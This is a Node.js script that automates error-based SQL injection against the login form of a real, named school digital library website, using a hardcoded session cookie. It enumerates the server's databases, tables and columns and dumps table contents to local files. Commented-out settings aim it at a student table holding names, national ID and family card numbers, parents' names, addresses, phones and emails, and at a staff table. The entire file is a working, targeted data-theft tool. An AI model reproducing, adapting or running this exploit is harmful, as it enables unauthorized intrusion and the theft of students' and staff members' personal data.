const axios = require('axios');
const { URLSearchParams } = require('url');
const fs = require('fs');
const path = require('path');
const { argv } = require('process');

const beforeTime = Date.now();

// require('dotenv').config({ path: (argv[0]) });
console.log(argv[2])
const env = fs.readFileSync(path.join(__dirname, argv[2]), 'utf8')
  .split('\n')
  .filter(line => line.trim() !== '' && !line.startsWith('#'))
  .reduce((acc, line) => {
    const [key, value] = line.split('=');
    acc[key] = value;
    return acc;
}, {});

const targetURL = 'https://digilib.smktexmaco-smg.sch.id/Login/get_login';
const cookie = 'ci_session=mak1udmasp4n4urlgsdsgs6edb; _ga=GA1.3.1047002590.1750700397';

const target_database = env.DATABASE.trim() || 'siatex_masterdb';
const target_table = env.TABLE?.trim() || '';
const target_columns = env.COLUMNS?.trim() || '';
const target_condition = env.CONDITION?.trim().replace(" is ", " = ") || ``;


// const target_database = 'siatex_masterdb';
// const target_table = 'ms_siswa';
// const target_columns = 'tahun_sis, idskh_sis, nisis_sis, nmasw_sis, idkel_sis, idagm_sis, notlp_sis, email_sis, almat_sis, tglsw_sis, sklah_sis, nmayh_sis, nmibu_sis, idgda_sis, extra_sis, nonik_sis, nmrkk_sis';
// const target_condition = `tahun_sis > 2022'`;

const filename = env.FILENAME.trim() || `temp.txt`;
const dumpPath = path.join(__dirname, 'dump');

async function req(payload) {
    const data = new URLSearchParams();
    data.append('nmapg_pgw', payload);
    data.append('paspw_pgw', 'test');

    try {
        const response = await axios.post(targetURL, data.toString(), {
        headers: {
            'Cookie': cookie,
            'Content-Type': 'application/x-www-form-urlencoded',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36',
            'Referer': 'https://digilib.smktexmaco-smg.sch.id/login'
        },
        validateStatus: () => true
        });

        const errorPattern = /XPATH syntax error: '\\[^']*'/;
        const match = errorPattern.exec(response.data);
        
        if (match) {
            const errorMessage = match[0];
            const extracted = errorMessage.replace("\\", "").substring(21);
            return extracted.substring(0, extracted.length-1);
        }

        return null;

    } catch (error) {
        return null;
    }
}

// async function req(payload) {
//     const data = new URLSearchParams();
//     data.append('nmapg_pgw', payload);
//     data.append('paspw_pgw', 'test');

//     try {
//         const response = await axios.post(targetURL, data.toString(), {
//         headers: {
//             'Cookie': cookie,
//             'Content-Type': 'application/x-www-form-urlencoded',
//             'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36',
//             'Referer': 'https://digilib.smktexmaco-smg.sch.id/login'
//         },
//         validateStatus: () => true
//         });

//         const errorPattern = /XPATH syntax error: '\\[^']*'/;
//         const match = errorPattern.exec(response.data);
        
//         if (match) {
//             const errorMessage = match[0];
//             const extracted = errorMessage.replace("\\", "").substring(21);
//             return extracted.substring(0, extracted.length-1);
//         }

//         return null;

//     } catch (error) {
//         return null;
//     }
// }

async function get(payload, { delayMs = 0, log = true } = {}) {
    if (log) console.log("Scanning...");

    let current = 1;
    let length = 31;
    let _break = false;
    const _payload = payload.replace('{sub2}', length);

    let data = [];

    while (!_break) {
        try {
            const r = await req(_payload.replace('{sub1}', current));

            if (!r) {
                _break = true;
                if (log) console.log("Scanned!");
            }

            current += length;
            data.push(r);

            if (log) console.log(`- `, r);
        } catch(err) {
            _break = true;
            console.log("Error: ", err);
        }

        if (delayMs) await delay(delayMs);
    }

    return data.join("");
}

function delay(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

async function getDatabases() {
    const payload = `' AND EXTRACTVALUE(1, CONCAT(0x5c, SUBSTRING((SELECT GROUP_CONCAT(schema_name SEPARATOR ';') FROM information_schema.schemata), {sub1}, {sub2})))-- -`;
    const data = await get(payload);

    return data;
}

async function getTables(database = target_columns) {
    const payload = `' AND EXTRACTVALUE(1, CONCAT(0x5c, SUBSTRING((SELECT GROUP_CONCAT(table_name SEPARATOR ';') FROM information_schema.tables WHERE table_schema = '${database}'), {sub1}, {sub2})))-- -`;
    const data = await get(payload);

    return data;
    
}

async function getColumns(database = target_database, table = target_table) {
    const payload = `' AND EXTRACTVALUE(1, CONCAT(0x5c, SUBSTRING((SELECT GROUP_CONCAT(column_name SEPARATOR ';') FROM information_schema.columns WHERE table_schema='${database}' AND table_name='${table}'), {sub1}, {sub2}))) -- -`;
    const data = await get(payload);

    return data;
}

async function getTableData(database = target_database, table = target_table, columns = target_columns) {
    const payload = `' AND EXTRACTVALUE(1, CONCAT(0x5c, SUBSTRING((SELECT GROUP_CONCAT(CONCAT_WS(' | ', ${columns}) SEPARATOR ';') FROM ${database}.${table}${target_condition ? ` WHERE ${target_condition}` : ''}), {sub1}, {sub2}))) -- -`;
    const data = await get(payload);

    return data;
}

async function save(data, name = filename, join = "\n") {
    
    const _path = path.join(dumpPath, name);
    fs.writeFile(_path, join ? (join + data.split(";").join(join)) : data, "utf-8", (err) => {
        if (err) return;

        console.log(`Saved: ${name}`);
        console.log(_path);
    });
}

async function saveCustom(payload, name = filename, join) {
    const data = await get(payload);
    
    const _path = path.join(dumpPath, name);

    fs.writeFile(_path, join ? (join + data.split(";").join(join)) : data, "utf-8", (err) => {
        if (err) return;

        console.log(`Saved: ${name}`);
        console.log(_path);
    });
}

async function saveDatabases(join = "\n- ") {
    const data = await getDatabases();
    save(data, undefined, join)
}

async function saveTables(database = target_database, join = "\n- ") {
    const data = await getTables(database);
    save(data, undefined, join)
}

async function saveTableData(columns = target_columns, table = target_table, database = target_database, join = "\n- ") {
    if (!columns.trim()) columns = (await getColumns()).replaceAll(";", ",");
    const data = await getTableData(database, table, columns);
    const header = `| ${columns.replaceAll(",", " | ")} |\n|${columns.split(",").map(() => '----').join("|")}|\n`;
    save(header + data, undefined, "\n")
}

async function saveColumns(table = target_table, database = target_database, join = "\n- ") {
    const data = await getColumns(database, table);
    save(data, undefined, join)
}

(async () => {
    console.log(env.ACTION);
    console.log(env);
    if (env.ACTION.trim() === "tabledata") await saveTableData();
    else if (env.ACTION.trim() === "columns") await saveColumns();
    else if (env.ACTION.trim() === "tables") await saveTables();
    else if (env.ACTION.trim() === "databases") await saveDatabases();
    else console.log('No Action!');

    const selisih = formatDuration(Date.now() - beforeTime);
    console.log(`Done! ${selisih}`)
})();

function formatDuration(ms) {
  const totalDetik = Math.floor(ms / 1000);
  const jam = Math.floor(totalDetik / 3600);
  const menit = Math.floor((totalDetik % 3600) / 60);
  const detik = totalDetik % 60;

  return `${jam.toString().padStart(2, '0')}:${menit.toString().padStart(2, '0')}:${detik.toString().padStart(2, '0')}`;
}

// saveCustom(`' AND EXTRACTVALUE(1, CONCAT(0x5c, (SELECT SUBSTRING(GROUP_CONCAT(idkel_sis), {sub1}, {sub2}) FROM siatex_masterdb.ms_siswa WHERE tahun_sis > 2022)))-- -`, 'test.txt');
// saveColumns("\n- ");
// saveTableData();
// saveColumns(`ms_pegawai`);

// (async () => {
//     const columns = (await getColumns()).replaceAll(";", ",");

//     console.log(columns);
//     saveTableData(columns);
// })();